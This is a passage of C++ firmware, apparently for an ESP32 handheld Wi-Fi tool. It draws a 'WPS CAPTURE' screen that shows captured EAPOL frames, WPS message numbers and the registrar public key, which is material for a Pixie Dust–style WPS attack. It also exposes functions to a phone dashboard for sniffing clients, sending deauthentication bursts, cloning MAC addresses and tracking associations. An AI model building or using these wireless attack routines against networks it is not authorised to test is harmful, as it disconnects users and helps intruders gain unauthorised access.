        if (ui.exitRequested(true)) break;
        if (ui.touch().pressed()) {
          ui.waitRelease(400);
          ui.touch().clearLatch();
          break;
        }
      }
    }
    if (millis() - began > 60000) break;

    if (!asleep && (int32_t)(wakeGuard - millis()) <= 0 &&
        millis() - lastDraw > 350) {
      lastDraw = millis();
      uint32_t frames;
      uint8_t seen, lastMsg;
      int pkLen;
      uint8_t pk[16];
      portENTER_CRITICAL(&gPixieMux);
      frames = gPixie.frames;
      seen = gPixie.seen;
      lastMsg = gPixie.lastMsg;
      pkLen = gPixie.pkLen;
      memcpy(pk, gPixie.pk, 16);
      portEXIT_CRITICAL(&gPixieMux);

      t.fillScreen(C_BG);
      ui.header("WPS CAPTURE", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char sb[40];
      ui.textFit(ssid.c_str(), sb, sizeof(sb), W - 24, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(sb, 12, 38, 2);
      t.setTextColor(C_MUTED, C_BG);
      char lb[40];
      snprintf(lb, sizeof(lb), "ch%u  %lums", ch, (unsigned long)(millis() - began));
      t.drawString(lb, 12, 62, 1);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("EAPOL", 12, 84, 1);
      t.setTextColor(C_GREEN, C_BG);
      snprintf(lb, sizeof(lb), "%lu frames", (unsigned long)frames);
      t.drawString(lb, 12, 96, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MESSAGES", 12, 124, 1);
      char ms[24];
      int p = 0;
      for (int m = 0; m < 8; m++) {
        if (seen & (1u << m)) ms[p++] = '1' + m;
        else ms[p++] = '-';
      }
      ms[p] = 0;
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(ms, 12, 136, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("REGISTRAR PUBKEY", 12, 164, 1);
      char hex[40] = "";
      if (pkLen > 0) {
        for (int i = 0; i < 8; i++) {
          char b[4];
          snprintf(b, sizeof(b), "%02X", pk[i]);
          strcat(hex, b);
        }
        strcat(hex, "..");
      } else {
        strcpy(hex, "waiting for M2");
      }
      t.setTextColor(C_GREEN, C_BG);
      t.drawString(hex, 12, 176, 1);

      ui.footer(st == ESP_OK ? "TAP / BOOT = STOP" : "WPS START FAILED");
    }
    delay(4);
  }

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  if (wpsOk) esp_wifi_wps_disable();
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  waitBootRelease(1500);
}


// Sniffer bridge used by the phone dashboard.
void sniffStart(const uint8_t *ap, uint8_t ch) {
  startClientSniff(ap != nullptr, ap, ch);
}

void sniffStop() { stopClientSniff(); }

int sniffCopy(ClientRef *out, int max) {
  if (!out || max <= 0) return 0;
  ClientInfo tmp[80];
  int n = copyClients(tmp, 80);
  if (n > max) n = max;
  for (int i = 0; i < n; i++) {
    memcpy(out[i].mac, tmp[i].mac, 6);
    memcpy(out[i].ap, tmp[i].ap, 6);
    out[i].ch = tmp[i].ch;
  }
  return n;
}

void sendDeauth(const ClientRef &c) {
  static uint16_t seq;
  sendDeauthBurst(c.mac, c.ap, c.ch, seq);
}

void sniffSetCloneMac(const uint8_t *mac) {
  if (mac) memcpy(gCloneMac, mac, 6);
}

bool sniffAssocPending() {
  return gAssocPending.exchange(false, std::memory_order_acq_rel);
}

}  // namespace wifi_tests
